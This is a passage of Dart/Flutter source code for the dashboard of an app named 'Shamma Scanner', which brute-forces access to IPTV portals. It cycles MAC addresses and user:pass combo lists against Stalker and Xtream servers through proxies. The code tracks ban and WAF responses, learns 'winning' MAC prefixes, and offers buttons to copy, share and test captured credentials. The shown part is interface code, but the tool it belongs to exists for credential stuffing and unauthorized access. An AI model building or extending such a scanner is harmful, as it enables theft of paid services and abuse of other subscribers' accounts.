        SizedBox(height: 230, child: listView),
    ]);
  }

  void _showHitActions(Map<String, dynamic> hit) {
    final isMag = hit['type'] == 'mag';
    final m3u = hit['m3u']?.toString() ?? '';
    showModalBottomSheet(
      context: context,
      backgroundColor: const Color(0xFF0D1A26),
      shape: const RoundedRectangleBorder(borderRadius: BorderRadius.vertical(top: Radius.circular(16))),
      builder: (ctx) => SafeArea(
        child: Column(mainAxisSize: MainAxisSize.min, children: [
          Container(
            margin: const EdgeInsets.only(top: 8, bottom: 4),
            width: 36, height: 4,
            decoration: BoxDecoration(color: Colors.white24, borderRadius: BorderRadius.circular(2)),
          ),
          Padding(
            padding: const EdgeInsets.symmetric(vertical: 6),
            child: Text(t('dash_quick_actions'), style: const TextStyle(color: Colors.white70, fontWeight: FontWeight.bold, fontSize: 13)),
          ),
          const Divider(color: Colors.white10, height: 1),
          ListTile(
            leading: const Icon(Icons.copy, color: Colors.cyanAccent, size: 20),
            title: Text(t('dash_copy_creds'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            onTap: () {
              final creds = isMag ? (hit['mac'] ?? '') : '${hit['user'] ?? ''}:${hit['pass'] ?? ''}';
              Clipboard.setData(ClipboardData(text: creds.toString()));
              Navigator.pop(ctx);
              ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('✓ Copié'), duration: Duration(seconds: 1), backgroundColor: Colors.green));
            },
          ),
          if (m3u.isNotEmpty) ListTile(
            leading: const Icon(Icons.playlist_add_check, color: Colors.purpleAccent, size: 20),
            title: Text(t('dash_copy_m3u_url'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            onTap: () {
              Clipboard.setData(ClipboardData(text: m3u));
              Navigator.pop(ctx);
              ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('✓ M3U copié'), duration: Duration(seconds: 1), backgroundColor: Colors.purple));
            },
          ),
          ListTile(
            leading: const Icon(Icons.dvr, color: Colors.tealAccent, size: 20),
            title: Text(t('dash_copy_config'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            onTap: () {
              Navigator.pop(ctx);
              _copyPortalConfig(hit);
            },
          ),
          ListTile(
            leading: const Icon(Icons.play_circle_outline, color: Colors.greenAccent, size: 20),
            title: Text(t('dash_test_playback'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            onTap: () {
              Navigator.pop(ctx);
              Navigator.push(context, MaterialPageRoute(builder: (_) => PlayerScreen(hit: hit, language: widget.language)));
            },
          ),
          ListTile(
            leading: const Icon(Icons.share, color: Colors.orangeAccent, size: 20),
            title: Text(t('dash_share_hit'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            onTap: () {
              Navigator.pop(ctx);
              final creds = isMag ? (hit['mac'] ?? '') : '${hit['user'] ?? ''}:${hit['pass'] ?? ''}';
              final live = hit['live'] ?? '0';
              Share.share('🎯 Hit Shamma Scanner\n$creds\n📺 Live: $live\n📡 ${hit['host'] ?? ''}');
            },
          ),
          const SizedBox(height: 8),
        ]),
      ),
    );
  }

  Future<bool> _confirmExit() async {
    if (!_isScanning) return true;
    final res = await showDialog<bool>(
      context: context,
      builder: (dialogContext) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(t('stop_scan_q'), style: const TextStyle(color: Colors.redAccent)),
        content: Text(t('stop_scan_msg'), style: const TextStyle(color: Colors.white)),
        actions: [
          TextButton(
            onPressed: () => Navigator.pop(dialogContext, false),
            child: Text(t('continue_scan'), style: const TextStyle(color: Colors.cyan)),
          ),
          ElevatedButton(
            style: ElevatedButton.styleFrom(backgroundColor: Colors.red),
            onPressed: () {
              _isScanning = false;
              Navigator.pop(dialogContext, true);
            },
            child: Text(t('stop_and_quit'), style: const TextStyle(color: Colors.white)),
          ),
        ],
      ),
    );
    return res ?? false;
  }

  /// v6.9.54 — Version COMPACTE du panneau Info Serveur pour le COCKPIT PRO :
  /// 3 lignes essentielles (URL + type + pays/latence) au lieu de 20 champs
  /// empilés. Un bouton « Détails » ouvre l'ancien panneau complet en
  /// bottom-sheet pour qui veut tout voir.
  Widget _buildServerInfoCompact() {
    const kBg = Color(0xFF0C0C1A);
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kResult = ThemeProvider.instance.current.cockResult;

    final si = _serverInfo;
    final typeLabel = widget.serverType.toUpperCase();
    final latencyMs = si?.latencyMs ?? 0;
    final country = si?.country ?? '';
    final city = si?.city ?? '';
    final cc = si?.countryCode ?? '';
    final flag = cc.isEmpty ? '🌐' : ServerInfoService.flagEmoji(cc);
    final httpStatus = si?.httpStatus ?? 0;
    // v6.9.57 — Priorité au dernier code reçu pendant le scan (évolue en
    // temps réel : 404, 512, 200, BAN_IP, T/O, 429…) ; fallback sur le code
    // de l'analyse initiale du serveur si le scan n'a pas démarré.
    final scanCode = _lastScanCode;

    // v6.9.55 — Infos panel/endpoint détectées (prioriser scan en cours sur
    // détection initiale). Même logique que _buildServerInfoPanel, en court.
    final panelBase = _detectedPanelName.isNotEmpty
        ? _detectedPanelName
        : (si?.panelSoftware ?? '');
    String endpointPath = _detectedEndpointPath.isNotEmpty
        ? _detectedEndpointPath
        : (si?.detectedPortalPath ?? '');
    if (endpointPath == '/' || endpointPath.isEmpty) {
      final p = Uri.tryParse(widget.server)?.path ?? '';
      if (p.isNotEmpty && p != '/') endpointPath = p;
    }
    final portalVer = _detectedPortalVersion.isNotEmpty
        ? _detectedPortalVersion
        : (si?.portalVersion ?? '');
    final panelParts = <String>[];
    if (panelBase.isNotEmpty) panelParts.add(panelBase);
    if (endpointPath.isNotEmpty && endpointPath != '/') panelParts.add(endpointPath);
    if (portalVer.isNotEmpty) panelParts.add('v$portalVer');
    final panelLine = panelParts.isEmpty ? '' : panelParts.join('  ·  ');

    // v6.9.57 — Code à afficher : scan en priorité, sinon analyse initiale.
    // Couleur sémantique (hit=vert, 2xx=vert, 3xx=cyan, 4xx=amber, 5xx=rouge,
    // BAN/T/O/FAIL=rouge, WAF=amber).
    String displayCode = '';
    Color statusColor = kMuted;
    if (scanCode.isNotEmpty) {
      displayCode = scanCode;
      final asInt = int.tryParse(scanCode);
      if (asInt != null) {
        if (asInt >= 200 && asInt < 300) statusColor = kResult;
        else if (asInt >= 300 && asInt < 400) statusColor = kInfo;
        else if (asInt >= 400 && asInt < 500) statusColor = const Color(0xFFFFB86B);
        else if (asInt >= 500) statusColor = const Color(0xFFFF5F5F);
      } else {
        // Codes texte (BAN_IP, BAN_MAC, T/O, FAIL, WAF, EXPIRED, HIT…)
        if (scanCode == 'HIT' || scanCode.startsWith('20')) statusColor = kResult;
        else if (scanCode == 'WAF' || scanCode == 'T/O' || scanCode == 'EXPIRED') statusColor = const Color(0xFFFFB86B);
        else if (scanCode == 'FAIL' || scanCode.startsWith('BAN')) statusColor = const Color(0xFFFF5F5F);
        else statusColor = kInfo;
      }
    } else if (httpStatus > 0) {
      displayCode = '$httpStatus';
      if (httpStatus >= 200 && httpStatus < 300) statusColor = kResult;
      else if (httpStatus >= 300 && httpStatus < 400) statusColor = kInfo;
      else if (httpStatus >= 400 && httpStatus < 500) statusColor = const Color(0xFFFFB86B);
      else if (httpStatus >= 500) statusColor = const Color(0xFFFF5F5F);
    }
    final modeLabel = widget.useProxies ? t('dash_proxy_mode') : t('dash_direct');
    final modeColor = widget.useProxies ? const Color(0xFFBFA060) : kInfo;

    return Container(
      padding: const EdgeInsets.fromLTRB(12, 12, 12, 12),
      decoration: BoxDecoration(
        color: kBg,
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        // En-tête : titre + chip type + latence
        Row(children: [
          Text(t('dash_target'),
              style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.w500)),
          const Spacer(),
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
            decoration: BoxDecoration(
              color: kInfo.withValues(alpha: 0.08),
              borderRadius: BorderRadius.circular(3),
              border: Border.all(color: kInfo.withValues(alpha: 0.3), width: 0.5),
            ),
            child: Text('$typeLabel${latencyMs > 0 ? '  ·  ${latencyMs}ms' : ''}',
                style: TextStyle(color: kInfo, fontSize: 9, letterSpacing: 0.8, fontWeight: FontWeight.w500)),
          ),
        ]),
        const SizedBox(height: 8),

        // URL serveur
        Container(
          padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
          decoration: BoxDecoration(color: kBgInner, borderRadius: BorderRadius.circular(6)),
          child: Row(children: [
            Icon(Icons.dns_outlined, color: kMuted, size: 12),
            const SizedBox(width: 6),
            Expanded(child: Text(widget.server,
                maxLines: 1, overflow: TextOverflow.ellipsis,
                style: const TextStyle(color: Color(0xFFD0D0D8), fontSize: 11, fontFamily: 'monospace'))),
          ]),
        ),

        // v6.9.55 — Ligne panel + endpoint (PPH / server/load.php / ...)
        if (panelLine.isNotEmpty) ...[
          const SizedBox(height: 6),
          Row(children: [
            Icon(Icons.memory, color: kMuted, size: 12),
            const SizedBox(width: 6),
            Expanded(child: Text(panelLine,
                maxLines: 1, overflow: TextOverflow.ellipsis,
                style: const TextStyle(color: Color(0xFFBFC8D0), fontSize: 10, fontFamily: 'monospace'))),
          ]),
        ],

        // v6.9.55 — Chips MODE (direct/proxy) + STATUS HTTP, visible d'un coup
        const SizedBox(height: 6),
        Row(children: [
          // Mode
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
            decoration: BoxDecoration(
              color: modeColor.withValues(alpha: 0.08),
              borderRadius: BorderRadius.circular(3),
              border: Border.all(color: modeColor.withValues(alpha: 0.3), width: 0.5),
            ),
            child: Text(modeLabel,
                style: TextStyle(color: modeColor, fontSize: 9, letterSpacing: 0.8, fontWeight: FontWeight.w500)),
          ),
          const SizedBox(width: 4),
          // Status courant (scan en temps réel ou analyse initiale)
          if (displayCode.isNotEmpty)
            Container(
              padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
              decoration: BoxDecoration(
                color: statusColor.withValues(alpha: 0.08),
                borderRadius: BorderRadius.circular(3),
                border: Border.all(color: statusColor.withValues(alpha: 0.3), width: 0.5),
              ),
              child: Text(
                  // Ajoute "HTTP " seulement pour les codes numériques
                  int.tryParse(displayCode) != null ? 'HTTP $displayCode' : displayCode,
                  style: TextStyle(color: statusColor, fontSize: 9, letterSpacing: 0.8, fontWeight: FontWeight.w500, fontFamily: 'monospace')),
            ),
          const Spacer(),
          if (widget.comboFileName != null)
            Flexible(child: Text(t('dash_macs_count').replaceAll('%1\$s', '${widget.combos.length}'),
                maxLines: 1, overflow: TextOverflow.ellipsis,
                style: TextStyle(color: kMuted, fontSize: 9, fontFamily: 'monospace'))),
        ]),

        // Localisation + statut scan
        if (country.isNotEmpty || city.isNotEmpty) ...[
          const SizedBox(height: 6),
          Row(children: [
            Text(flag, style: const TextStyle(fontSize: 12)),
            const SizedBox(width: 6),
            Expanded(child: Text(
              [country, city].where((s) => s.isNotEmpty).join('  ·  '),
              maxLines: 1, overflow: TextOverflow.ellipsis,
              style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 10))),
            if (_isScanning) ...[
              Container(width: 6, height: 6, decoration: BoxDecoration(color: kResult, shape: BoxShape.circle)),
              const SizedBox(width: 4),
              Text(t('dash_scan_lbl'),
                  style: TextStyle(color: kResult, fontSize: 9, letterSpacing: 0.8, fontWeight: FontWeight.w500)),
            ],
          ]),
        ],

        // v6.9.66 — RENSEIGNEMENTS : infos serveur remontées du bottom-sheet
        // directement sur le dashboard. Chaque chip n'apparaît que si la donnée
        // existe (évite les « N/A » — connexions/heure surtout en Xtream).
        Builder(builder: (_) {
          final isp = (si?.isp.isNotEmpty == true) ? si!.isp : (si?.org ?? '');
          final hasConns = si?.activeCons != null && si?.maxCons != null && (si?.maxCons ?? 0) > 0;
          final srvTime = (si?.xtreamTime?.isNotEmpty == true)
              ? '${si!.xtreamTime}${si.xtreamTimezone?.isNotEmpty == true ? ' · ${si.xtreamTimezone}' : ''}'
              : '';
          final ports = (si?.openPorts.isNotEmpty == true) ? si!.openPorts.join(',') : '';
          final wafTxt = (si?.hasWaf == true) ? (si!.wafType.isNotEmpty ? si.wafType : t('g_yes_short')) : t('g_no_short');
          final cells = <Widget>[];
          if (isp.isNotEmpty) cells.add(_intelChip(t('dash_isp'), isp, const Color(0xFFB8A6FF)));
          if (hasConns) cells.add(_intelChip(t('dash_conns'), '${si!.activeCons} / ${si.maxCons}', const Color(0xFFFFB86B)));
          if (srvTime.isNotEmpty) cells.add(_intelChip(t('dash_srv_time'), srvTime, kInfo));
          if (ports.isNotEmpty || si?.hasWaf == true) {
            cells.add(_intelChip(t('dash_ports_waf'), '${ports.isEmpty ? '—' : ports} · $wafTxt', kResult));
          }
          final tags = <Widget>[];
          Widget tag(String txt, Color c) => Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
            decoration: BoxDecoration(color: c.withValues(alpha: 0.08), borderRadius: BorderRadius.circular(3)),
            child: Text(txt, style: TextStyle(color: c, fontSize: 9)),
          );
          if (si != null) {
            if (si.isVpn) tags.add(tag('VPN', const Color(0xFFFFB86B)));
            else if (si.isHosting) tags.add(tag(t('dash_hosting'), const Color(0xFFFFB86B)));
            else if (isp.isNotEmpty) tags.add(tag(t('dash_resid'), kResult));
            if (si.serverSoftware.isNotEmpty) tags.add(tag(si.serverSoftware, kMuted));
          }
          if (cells.isEmpty && tags.isEmpty) return const SizedBox.shrink();
          return Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
            const SizedBox(height: 10),
            Text(t('dash_intel'),
                style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1, fontWeight: FontWeight.w500)),
            const SizedBox(height: 5),
            if (cells.isNotEmpty)
              GridView.count(
                crossAxisCount: 2, shrinkWrap: true,
                physics: const NeverScrollableScrollPhysics(),
                mainAxisSpacing: 5, crossAxisSpacing: 5, childAspectRatio: 4.2,
                children: cells,
              ),
            if (tags.isNotEmpty) ...[
              const SizedBox(height: 6),
              Wrap(spacing: 4, runSpacing: 4, children: tags),
            ],
          ]);
        }),

        // v6.9.66 — SANTÉ LIVE : distribution des 100 derniers codes en une
        // barre empilée, toujours visible (l'info du popup Diagnostic d'un coup).
        Builder(builder: (_) {
          final segs = _liveHealthSegments();
          if (segs.length < 2 && !_isScanning) return const SizedBox.shrink();
          if (segs.isEmpty) return const SizedBox.shrink();
          return Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
            const SizedBox(height: 10),
            Text(t('dash_health_live'),
                style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1, fontWeight: FontWeight.w500)),
            const SizedBox(height: 5),
            ClipRRect(
              borderRadius: BorderRadius.circular(3),
              child: Row(children: [
                for (final s in segs)
                  Expanded(flex: (s.$2 * 1000).round().clamp(1, 1000),
                      child: Container(height: 10, color: s.$1)),
              ]),
            ),
            const SizedBox(height: 4),
            Wrap(spacing: 10, runSpacing: 2, children: [
              for (final s in segs)
                Text('${s.$3} ${s.$4}%',
                    style: TextStyle(color: s.$1, fontSize: 9, fontFamily: 'monospace')),
            ]),
          ]);
        }),

        // Bouton "Détails" (ouvre l'ancien panneau complet)
        const SizedBox(height: 8),
        Align(
          alignment: Alignment.centerRight,
          child: InkWell(
            onTap: () {
              showModalBottomSheet(
                context: context,
                backgroundColor: const Color(0xFF0A0A14),
                isScrollControlled: true,
                shape: const RoundedRectangleBorder(borderRadius: BorderRadius.vertical(top: Radius.circular(16))),
                builder: (_) => DraggableScrollableSheet(
                  expand: false, initialChildSize: 0.75, minChildSize: 0.4, maxChildSize: 0.95,
                  builder: (_, sc) => SingleChildScrollView(
                    controller: sc,
                    padding: const EdgeInsets.all(12),
                    child: _buildServerInfoPanel(),
                  ),
                ),
              );
            },
            child: Text(t('dash_server_details'),
                style: TextStyle(color: kInfo, fontSize: 10, letterSpacing: 0.8, fontWeight: FontWeight.w500)),
          ),
        ),
      ]),
    );
  }

  /// v6.9.66 — Petit chip « renseignement » : libellé minuscule + valeur mono.
  Widget _intelChip(String label, String value, Color color) {
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 5),
      decoration: BoxDecoration(
        color: const Color(0xFF11111C),
        borderRadius: const BorderRadius.only(
          topRight: Radius.circular(6), bottomRight: Radius.circular(6)),
        border: Border(left: BorderSide(color: color, width: 2)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, mainAxisAlignment: MainAxisAlignment.center, children: [
        Text(label, style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 9)),
        Text(value, maxLines: 1, overflow: TextOverflow.ellipsis,
            style: const TextStyle(color: Color(0xFFD0D0D8), fontSize: 11, fontFamily: 'monospace')),
      ]),
    );
  }

  /// v6.9.66 — Carte MACS & COMBOS : renseignements sur les identifiants testés.
  /// Centrée sur les MAC (MAG/Stalker) ; masquée pour les autres types.
  Widget _buildMacsCombosPanel() {
    if (widget.serverType != 'mag') return const SizedBox.shrink();
    const kBg = Color(0xFF0C0C1A);
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kResult = ThemeProvider.instance.current.cockResult;

    final oui = _macOui(_lastTestedMac);
    final hitMac = _lastHitMac;

    Widget macBox(String label, String value, Color valueColor) => Expanded(
      child: Container(
        padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 6),
        decoration: BoxDecoration(color: kBgInner, borderRadius: BorderRadius.circular(6)),
        child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
          Text(label, style: const TextStyle(color: kMuted, fontSize: 9)),
          Text(value.isEmpty ? '—' : value, maxLines: 1, overflow: TextOverflow.ellipsis,
              style: TextStyle(color: value.isEmpty ? kMuted : valueColor, fontSize: 11, fontFamily: 'monospace')),
        ]),
      ),
    );

    return Container(
      padding: const EdgeInsets.fromLTRB(12, 12, 12, 12),
      decoration: BoxDecoration(
        color: kBg,
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        // En-tête
        Row(children: [
          Text(t('dash_macs_combos'),
              style: const TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.w500)),
          const Spacer(),
          if (widget.comboFileName != null)
            Flexible(child: Text(widget.comboFileName!,
                maxLines: 1, overflow: TextOverflow.ellipsis,
                style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 10, fontFamily: 'monospace'))),
        ]),
        const SizedBox(height: 10),

        // Préfixe OUI en cours
        if (oui.isNotEmpty) ...[
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
            decoration: BoxDecoration(color: kBgInner, borderRadius: BorderRadius.circular(6)),
            child: Row(children: [
              Icon(Icons.memory, color: kInfo, size: 13),
              const SizedBox(width: 6),
              Text(t('dash_cur_prefix'), style: const TextStyle(color: kMuted, fontSize: 10)),
              const Spacer(),
              Text(oui, style: TextStyle(color: kInfo, fontSize: 12, fontFamily: 'monospace')),
            ]),
          ),
          const SizedBox(height: 8),
        ],

        // Dernier MAC testé / hit
        Row(children: [
          macBox(t('dash_last_mac_tested'), _lastTestedMac, const Color(0xFFD0D0D8)),
          const SizedBox(width: 6),
          macBox(t('dash_last_mac_hit'), hitMac, kResult),
        ]),

        // Préfixes gagnants (apprentissage)
        const SizedBox(height: 10),
        Text(t('dash_winning_prefixes'),
            style: const TextStyle(color: kMuted, fontSize: 9)),
        const SizedBox(height: 5),
        if (_winningPrefixes.isEmpty)
          Text(t('dash_no_winning_prefix'),
              style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 10, fontStyle: FontStyle.italic))
        else
          Wrap(spacing: 5, runSpacing: 5, children: [
            for (final p in _winningPrefixes)
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
                decoration: BoxDecoration(
                  color: kResult.withValues(alpha: 0.1),
                  borderRadius: BorderRadius.circular(4),
                ),
                child: Text('${p.prefix}  ×${p.hitCount}',
                    style: TextStyle(color: kResult, fontSize: 10, fontFamily: 'monospace')),
              ),
          ]),
      ]),
    );
  }

  Widget _buildServerInfoPanel() {
    final si = _serverInfo;
    final typeLabel = widget.serverType.toUpperCase();
    final typeColor = widget.serverType == 'xtream'
        ? Colors.deepPurple
        : widget.serverType == 'mag'
            ? Colors.blue
            : Colors.teal;

    return Container(
      padding: const EdgeInsets.all(10),
      decoration: BoxDecoration(
        border: Border.all(color: Colors.cyan.withValues(alpha: 0.7)),
        borderRadius: BorderRadius.circular(10),
        color: Colors.cyan.withValues(alpha: 0.03),
      ),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          // ── En-tête ──────────────────────────────────────────
          Row(children: [
            const Icon(Icons.radar, color: Colors.cyanAccent, size: 15),
            const SizedBox(width: 6),
            Text('🌐 ${t('info_server')}', style: const TextStyle(color: Colors.cyanAccent, fontWeight: FontWeight.bold, fontSize: 13)),
            const Spacer(),
            Container(
              padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
              decoration: BoxDecoration(color: typeColor, borderRadius: BorderRadius.circular(4)),
              child: Text(typeLabel, style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
            ),
            if (_serverAnalyzing) ...[
              const SizedBox(width: 8),
              const SizedBox(width: 12, height: 12,
                  child: CircularProgressIndicator(strokeWidth: 1.5, color: Colors.cyanAccent)),
            ],
          ]),
          const SizedBox(height: 6),

          // ── Infos de base ────────────────────────────────────
          _dashRow(Icons.dns_outlined, t('lbl_portal'), widget.server, Colors.yellow),
          _dashRow(Icons.settings_input_antenna, t('lbl_mode'),
              widget.useProxies ? t('mode_proxy') : t('mode_direct'), Colors.purpleAccent),
          _dashRow(Icons.person_outline, t('lbl_scanner'), widget.scannerName, Colors.white70),
          if (widget.comboFileName != null)
            _dashRow(Icons.insert_drive_file_outlined, 'Fichier',
                '${widget.comboFileName!}  (${widget.combos.length} MACs)', Colors.amberAccent),

          // ── Panel software + Code HTTP ────────────────────────
          Builder(builder: (_) {
            // Panel détecté : priorité au nom spécifique (get_panel_info), puis
            // au logiciel détecté via signature (PPH, XUI, EVO, FalconX…), puis
            // fallback générique "Stalker Portal". Dans tous les cas, on annote
            // avec l'endpoint réel (/portal.php, /c/portal.php, /server/load.php)
            // pour que l'utilisateur voie le type de portail Stalker utilisé.
            String? base;
            if (_detectedPanelName.isNotEmpty) {
              base = _detectedPanelName;
            } else if (si?.panelSoftware.isNotEmpty == true) {
              base = si!.panelSoftware;
            }
            // Endpoint path + version : disponibles DÈS L'ANALYSE serveur
            // (si.detectedPortalPath / si.portalVersion), affinés ensuite par
            // le scan en cours (_detectedEndpointPath / _detectedPortalVersion).
            // → affichés dès le démarrage, pas besoin d'attendre un hit.
            // v6.9.34 — fallback sur le chemin de widget.server (l'URL saisie
            // contient souvent déjà le path final : /c/, /portal.php, etc.)
            // + un "/" tout seul n'est pas un endpoint utile → on l'ignore.
            String endpointPath = _detectedEndpointPath.isNotEmpty
                ? _detectedEndpointPath
                : (si?.detectedPortalPath ?? '');
            if (endpointPath == '/' || endpointPath.isEmpty) {
              final p = Uri.tryParse(widget.server)?.path ?? '';
              if (p.isNotEmpty && p != '/') endpointPath = p;
            }
            final portalVer = _detectedPortalVersion.isNotEmpty
                ? _detectedPortalVersion
                : (si?.portalVersion ?? '');
            final parts = <String>[];
            if (base != null) parts.add(base);
            if (endpointPath.isNotEmpty && endpointPath != '/') parts.add(endpointPath);
            if (portalVer.isNotEmpty) parts.add('v$portalVer');
            final fullPanel = parts.isEmpty ? null : parts.join(' · ');

            // Libellé lisible du type de portail Stalker (v6.9.34).
            // Même sans hit encore, on devine à partir du chemin présent
            // dans l'URL d'origine. "en détection" si vraiment rien connu.
            String portalType;
            final p = endpointPath.toLowerCase();
            if (p.contains('server/load.php')) {
              portalType = 'STALKER server/load.php';
            } else if (p.contains('c/portal.php')) {
              portalType = 'STALKER c/portal.php';
            } else if (p.endsWith('/portal.php') || p.contains('portal.php')) {
              portalType = 'STALKER portal.php';
            } else if (p.endsWith('/c/') || p.endsWith('/c')) {
              portalType = 'STALKER /c/ (classique)';
            } else if (p == '/stalker_portal/server/load.php'
                    || p.contains('stalker_portal')) {
              portalType = 'STALKER stalker_portal/server/load.php';
            } else if (endpointPath.isNotEmpty) {
              portalType = 'STALKER $endpointPath';
            } else {
              portalType = 'en détection…';
            }
            final codeColor = _lastHttpCode == '200' || _lastHttpCode == '404' || _lastHttpCode == '512' || _lastHttpCode.startsWith('200')
                ? Colors.greenAccent
                : _lastHttpCode == 'BAN_IP' || _lastHttpCode == 'BAN' || _lastHttpCode == 'FAIL'
                    ? Colors.redAccent
                    : _lastHttpCode == 'BAN_MAC'
                        ? Colors.deepOrange
                    : _lastHttpCode == 'EXPIRED'
                        ? Colors.orange
                        : _lastHttpCode.isNotEmpty
                            ? Colors.amber
                            : Colors.white38;
            final modeLabel = switch (widget.serverType) {
              'xtream'    => 'XTREAM',
              'mag'       => 'STALKER',
              'm3u'       => 'M3U',
              'universal' => 'AUTO',
              _           => widget.serverType.toUpperCase(),
            };
            return Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
              // Panel : affiché seulement si chemin réel ou logiciel détecté
              if (fullPanel != null)
                _dashRow(Icons.developer_board, 'Panel', fullPanel, Colors.white70),
              // MODE : type serveur
              _dashRow(Icons.tune, 'MODE', modeLabel, Colors.cyanAccent),
              // Type de portail (STALKER uniquement) — toujours visible pour
              // qu'on voie d'un coup d'œil si c'est un /c/, portal.php ou
              // server/load.php, demandé par Rahou (v6.9.34).
              if (widget.serverType == 'mag' || widget.serverType == 'universal')
                _dashRow(Icons.account_tree_outlined, 'Type', portalType,
                    portalType == 'en détection…' ? Colors.white54 : Colors.amberAccent),
              // THREADS
              _dashRow(Icons.developer_board, 'THREADS',
                  '${widget.threads}',
                  Colors.white70),
              // PROFIL
              _dashRow(Icons.person_outline, 'PROFIL', 'Auto', Colors.white54),
              // TOKEN : affiché pour MAG/Stalker (—= pas encore de hit, valeur sinon)
              if (widget.serverType == 'mag' || widget.serverType == 'universal')
                _dashRow(Icons.vpn_key_outlined, 'TOKEN',
                    _currentMagToken.isEmpty ? '—' : _currentMagToken,
                    _currentMagToken.isEmpty ? Colors.white38 : Colors.orangeAccent),
              // STATUS : dernier MAC testé + code HTTP côte à côte
              if (_lastTestedMac.isNotEmpty)
                _statusRow(_lastTestedMac, _lastHttpCode, codeColor),
              // ── Stealth / Anti-ban ──────────────────────────────
              const SizedBox(height: 4),
            ]);
          }),

          // ── Infos analyse (disponibles après ~5s) ───────────
          if (si != null) ...[
            const Padding(
              padding: EdgeInsets.symmetric(vertical: 5),
              child: Divider(color: Colors.white12, height: 1),
            ),

            // IP + latence
            Row(children: [
              Expanded(child: _dashRow(Icons.router, 'IP', si.ip, Colors.cyanAccent)),
              const SizedBox(width: 6),
              _latencyBadge(si.latencyMs),
            ]),

            // Géolocalisation
            _dashRow(Icons.flag, 'Pays',
                '${ServerInfoService.flagEmoji(si.countryCode)}  ${si.country} (${si.countryCode})',
                Colors.white),
            _dashRow(Icons.location_city, 'Ville', '${si.city}, ${si.region}', Colors.white70),
            _dashRow(Icons.business, 'FAI', si.isp, Colors.white60),
            _dashRow(Icons.access_time, 'Fuseau', si.timezone, Colors.white54),

            // Logiciel + ports
            if (si.serverSoftware != '?')
              _dashRow(Icons.web, 'Serveur HTTP', si.serverSoftware, Colors.white60),
            if (si.openPorts.isNotEmpty)
              _dashRow(Icons.settings_ethernet, 'Ports ouverts',
                  si.openPorts.join('  •  '), Colors.greenAccent),

            // Xtream: connexions actives
            if (si.activeCons != null || si.maxCons != null) ...[
              const Padding(
                padding: EdgeInsets.symmetric(vertical: 5),
                child: Divider(color: Colors.white12, height: 1),
              ),
              Row(children: [
                const Icon(Icons.people, size: 13, color: Colors.orangeAccent),
                const SizedBox(width: 6),
                Text('Connexions actives : ', style: TextStyle(fontSize: 11, color: Colors.grey.shade500)),
                Text('${si.activeCons ?? '?'} / ${si.maxCons ?? '?'}',
                    style: TextStyle(
                      fontSize: 13,
                      fontWeight: FontWeight.bold,
                      color: (si.activeCons ?? 0) > 0 ? Colors.orangeAccent : Colors.greenAccent,
                      fontFamily: 'monospace',
                    )),
              ]),
              if (si.xtreamTime != null)
                _dashRow(Icons.watch_later_outlined, 'Heure serveur', si.xtreamTime!, Colors.white60),
            ],
          ] else if (_serverAnalyzing)
            Padding(
              padding: const EdgeInsets.only(top: 6),
              child: Row(children: [
                const SizedBox(width: 14, height: 14,
                    child: CircularProgressIndicator(strokeWidth: 1.5, color: Colors.cyanAccent)),
                const SizedBox(width: 8),
                Text(t('dash_analyzing_server'), style: TextStyle(fontSize: 11, color: Colors.grey.shade500)),
              ]),
            ),

          // ── Statut scan ──────────────────────────────────────
          const Padding(
            padding: EdgeInsets.symmetric(vertical: 5),
            child: Divider(color: Colors.white12, height: 1),
          ),
          Row(children: [
            Icon(
              _isScanning ? Icons.play_circle_filled : Icons.stop_circle_outlined,
              size: 13,
              color: _isScanning ? Colors.greenAccent : Colors.grey,
            ),
            const SizedBox(width: 6),
            Text(
              '${t('lbl_status')} : ${_isScanning ? t('scan_in_progress') : t('scan_finished')}',
              style: TextStyle(
                fontSize: 12,
                color: _isScanning ? Colors.greenAccent : Colors.grey,
                fontWeight: FontWeight.bold,
              ),
            ),
          ]),
        ],
      ),
    );
  }

  Widget _dashRow(IconData icon, String label, String value, Color valueColor) =>
      infoRow(icon, label, value, valueColor);

